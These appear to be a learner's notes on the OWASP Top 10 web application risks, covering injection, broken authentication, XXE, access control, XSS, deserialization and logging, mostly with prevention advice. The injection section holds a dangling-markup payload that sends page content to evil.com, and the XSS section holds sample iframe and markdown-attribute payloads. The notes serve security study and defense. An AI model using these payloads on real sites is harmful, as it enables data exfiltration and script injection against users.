# Infosec Attacks

## Attack Types
1. Injection
2. Broken Authentication
3. Sensitive Data Exposure
4. XML External Entities (XXE)
5. Broken Access Control
6. Security Misconfiguration
7. Cross Site Scripting (XSS)
8. Insecure Deserialization
9. Using Components with Known Vulnerabilities
10. Insufficient Logging and Monitoring


## A1 - Injection
Injection such as sql, noSql, OS, LDAP, occur when untrusted data is sent to an interpreter as part of a command or query.  It can trick the interpreter into performing unintended commands, or allow access to sensitive information

Vulnerabilities found in SQL, LDAP, XPath, NoSql Queries, OS Commands, XML parsers, SMTP headers, Expression languages, ORM queries 
- when user submitted data is not validated, filtered, or sanitized
- dynamic queries or non-parameterized calls without context aware escapings are used directly in interpreter
- hostile data is used within Object Relational Mapping (ORM) search params to extract additional, sensitive records
- hostile data is directly used or concatenated, such that the SQL or command contains both structure and hostile data in dynamic queries, commands, or stored procedures

To find vulnerabilities, check
- parameters
- headers
- url
- cookies
- json
- soap
- xml


### HTML Injection

Hanging quote 
* rendering html, use a meta tag such as <meta http-equiv="refresh" content='0; url=https://evil.com/log.php?text=   and another bit of html that ends with a ' 


### Content Spoofing
If a site renders a parameter directly as content, it can be changed to some other content, which could encourage a user to perform an unsafe action.  An error message can become "Your account has been hacked.  Call this number and give us all your infos in oder to 'fix' it."

###  CRLF Injection

Characters representing a new line: 
- %0D%0A 
- \r\n
- 0x0a

Combined with http request/response headers can lead to http response smuggling and splitting

Attacks include:
* cache poisoning
* firewall evasion
* request hijacking
* http response splitting

These are difficult attacks to achieve


## A2 - Broken Authentication
App functions related to auth and session mgmnt are often implemented incorrectly, allowing attackers to compromise passwords, keys, tokens, or exploit other flaws to assume user ids temporarily or permanently

Attackers have lists of leaked credentials for:
- credential stuffing
- default administrative account lists
- automated brute force
- dictionary attack tools

Session mgmt attacks, particularly using unexpired session tokens.  Attackers can detect vulnerabilities manually, then exploit them using automated tools, user lists, dictionary attacks.   With only access to a few user accounts or one admin account, they can compromise the whole system:
- money laundering
- Social Security fraud
- ID theft
- disclosure of legally protected highly sensitive info.

## A3 - Sensitive Data Exposure
Sensitive data is often not properly protected: financial, healthcare, PII. Attackers can steal or modify data to conduct credit card fraud, id theft, other crimes.

Data Types: PII: Personally Identifiable Information, esp Credit Cards, passwords
PHI: Personal Health Information
Proprietary Data

Most common flaw is simply not encrypting.  MITM attacks get past any crypt without having to break it.  Legal liability if data is exposed.

* avoid passing/storing data in clear text
* External traffic is especially dangerous
* old or weak crypto algorithms used by default or legacy code
* crypto key management (default/reused keys)
* browser headers missing
* verify if the received server certificate is valid
* data logged as plain text in app or server logs
* always classify data to id which is sensitive according to laws/business needs
* don't store unnecessarily
* encrypt all sensitive data at rest and in transit
* ensure standard algorithms, protocols and keys are in place
* disable cacheing for responses with sensitive data
* store passwords using strong adaptive and salted hashing functions with a work factor (delay factor) such as argon2, scrypt, bcrytp, or pbkdf2
* independently verify the effectiveness of any security measures taken

## A4 - XML External Entities (XXE)
Many older, poorly configured XML processors eval external entity refs within xml docs.  These can be used to disclose internal files using the file URI handler, internal file shares, internal port scanning, remote code exec. and denial of service attacks

vulnarble if:
* can upload xml
* include hostile content in an xml document
* the app uses SAML (SAML uses XML for id assertions)
* the app uses SOAP < v1.2

Many older systems allow this.  SAST tools can discover these vulnerabilities automatically.  DAST tools require additional manual steps to detect and exploit the issue.  Manual testers need to be trained in how to test for XXE as well.  Flaws can be used:
* extract data
* execute remote request on server
* scan internal systems
* DOS attack
* more

To Prevent:
* use less complex data formats such as JSON
* avoid serialization of sensitive data
* patch/upgrade all XML processors and libraries, use dependency checkers
* use SOAP > v1.2
* disable XML external entity and DTD processing in all XML parsers
* use whitelisting for server side input validation, filtering, or sanitization
* verify that XML or XSL file upload functionality validates incoming XML using XSD validation or similar
* use manual review and SAST tools to detect XXE in source code.   
* consider using virtual patching, api security gateways, or web app firewalls (WAFs) to detect, monitor, and block XXE attacks

## A5 - Broken Access Control
Restrictions on what authd users are allowed to do are often not properly enforced.  Attackers can exploit these flaws to access unauthd functionality and/or data: access other user accounts, view sensitive files, modify user data, change access rights

Vulnerabilities
* SAST and DAST tools can detect absence of control, but cannot verify if functional when present
* lack of automated testing makes these issues common, as well as lack of dev. knowledge.  Manual testing required.
    * http method (get vs. put)
    * controller
    * direct object refs
* attackers act as authorized users/admins, access privileged functions, create/access/update every record
    * bypass access control checks by modifying the URL, application state, or HTML page, or using a custom API attack tool
    * allow the primary key to be changed to another users record, permitting viewing or editing someone else's account
    * elevation of privilege - acting as a user without being logged in, or acting as admin when just a regular user
    * metadata manipulation: replaying or tampering with JSON web token (JWT), access control token, cookie, or hidden field manipulated to elevate privilege, or abuse JWT invalidation
    * CORS misconfiguation allows unauthd API access
    * force browsing to authd pages as unauthd user or to privileged pages as standard user.  Access API with missing access controls for post, put, and delete

To Prevent:
* deny by default
* implement access control mechanisms once, and reuse them throughout
* model level controls should enforce record ownership
* unique app business limit reqs should be enforced by domain models
* disable web server directory listing and ensure file metadata (.git) not present in web roots
* log access control failures and notify admin when appropriate (repeated failures)
* rate limit API and controller access to minimize harm from atomated attack tools
* JWT tokens should be invalidated on server after logout

## A6 - Security Misconfiguration
Most commonly seen issue.  Results from insecure default configs, incomplete or ad hoc configs, open cloud storage, misconfigured http headers, error msgs that reveal info. 

Attackers will try to exploit unpatched flaws, access default accounts, unused pages, unprotected files and directories to gain unauthd access or knowledge of system.  Automated tools can be used to find flaws. Attacks can happen at any level:
* network services
* platform
* web server
* app server
* database
* framework
* custom code
* pre-installed virtual machines
* containers
* storage  

Vulnerable if:
* missing security hardening across any part of stack
* improperly configured permissions on cloud services
* unnecessary features enabled/installed: ports, services, pages, accounts, privileges
* default accounts and passwords still enabled/unchanged
* error handling reveals stack traces or other overly informative error msgs to users
* for upgraded systems: latest sec features not enabled or configured properly
* sec settings in app servers, frameworks - not set to secure values
* server doesn't send sec. headers or directives, or are not set to secure values
* software out of date or vulnerable

To prevent:
* Repeatable hardening process that makes it fast and easy to deploy an environment that is properly locked down.  Dev, staging, and prod should all be configured the same, with different creds used in each env.  Process should be automated to minimize human error in setting up a new env.
* minimal platform with no unnecessary features.  Remove or install unused features/frameworks, samples
* have a regular task to review and update configs, patch and update, review cloud storage permissions
* segmented app architecture that provides effective, secure separation between components
* automated process to verify the effectiveness of configs and settings in all envs

## A7 - Cross-Site Scripting (XSS)
XSS flaws occur whenever an app includes untrusted data in a new web page without proper validation or escaping, or updates existing web page with user supplied data using a browser api that can create html or javascript.  XSS allows attackers to exec. scripts in victims browser which can hijack user session, deface web site, redirect user to malicious site

* automated tools can detect and exploit all three forms of xss, and there are freely available exploitation frameworks
* impact severe for stored XSS, moderate for reflected and dom XSS
* attackers can use XSS to defeat any automated CSRF defense the app might employ
* attack can result in remote code exec. on victims browser: 
    * stealing creds, sessions
    * delivering malware
    * account takeover
    * MFA bypass
    * DOM node replacement or defacement (trojan login panels
    * key logging
 Reflected XSS
Application or API includes unvalidated and unescaped user input as part of html output.  Attacker can exec. arbitrary html and javascript in victims browser.

Stored XSS
App or API stores unsanitized user input that is viewed at a later time by another user or admin.  Considered high/critical risk.

DOM XSS
JS frameworks, SPAs, and APIs that dynamically include attacker-controllable data to a page 

Prevention: separate program from data
* use frameworks such as RoR, ReactJs that automaticaly escape XSS by design.  Learn limitations of each framework.
* excape untrusted http req. data based on context 
* apply context sensitive encoding when modifying browser doc on client side. 
* Content Security Policy (CSP) can mitigate against most XSS 


XSS Attack
<iframe src="javascript:alert(`xss`)">

* markdown editor
    * [test](http://www.torontowebsitedeveloper.com "test ismap="alert xss" yyy="test"\ ")  can become <a title="'test" ismap="alert xss" yyy="test" &#39; ref="http://www.toronotwebsi\ tedeveloper.com">test</a> 

## A8 - Insecure Deserialization
Often leads to remote code exec.  Even if deserialization flaws don't result in remote code exec, they can be used to perform attacks: replay, injection, and privilege escalation.  Serialization is translating a data structure or object into a format that can be stored, transmitted, reconstructed later.

* exploitation is difficult - off the shelf tools often require changes to underlying code
* some tools can discover flaws, but require manual verification
* can result in 
    * object and data structure related attacks (modiy app logic)
    * remote code exec (very serious)
    * data tampering such as access control, where existing data structures are used, but content is changed

Prevention
* don't accept serialized objects from untrusted sources
* use serialization that only allows permitted data types
* implement integrity checks on serialized objects such as digital signatures
* enforce strict type constraints during deserialization (weak defense)
* isolating and runnign code that deserializes in low privilege envs  
* log deserialization failures such as type mismatch
* restrict network connections from containers/servers that deserialize

## A9 - Using Components with Known Vulnerabilities
Components such as libraries, frameworks, run with same privileges as app.  If vulnarable, attack can facilitate serious data loss or server takeover. Components, gems, libraries, servers, frameworks, dependencies may be out of date and have known vulnerabilities.

*   There are automated tools to find unpatched or misconfigured systems - Shodan IoT search engine can find devices that still suffer from heartbleed vulnerability from 2014

## A10 - Insufficient Logging and Monitoring
coupled with missing or ineffective integration with incidence response, allows attackers to further attack systems, maintain persistence, pivot to more systems, and tamper, extract, or destroy data.  Time to detect breach is often over 200 days, typically by external party rather than internal process or monitoring.

Prevention:
* auditable events such as logins, failed logins, high-value transactions
* warnings and error messages should log clear, useful messages
* monitor logs and apis for suspicious activity
* store logs not just locally
* have appropriate allerting/escalation thresholds in place
* pen testing and scans by DAST tols such as OWASP ZAP) should trigger alerts
* app should be able to escalate, detect, alert for active attacks in real time
* logging and alerting events should be invisible to users or attackers
* logs generated should be consumable by a centralized log management solution
* high value transations should have an audit trail with integrity controls to prevent tampering and deletion
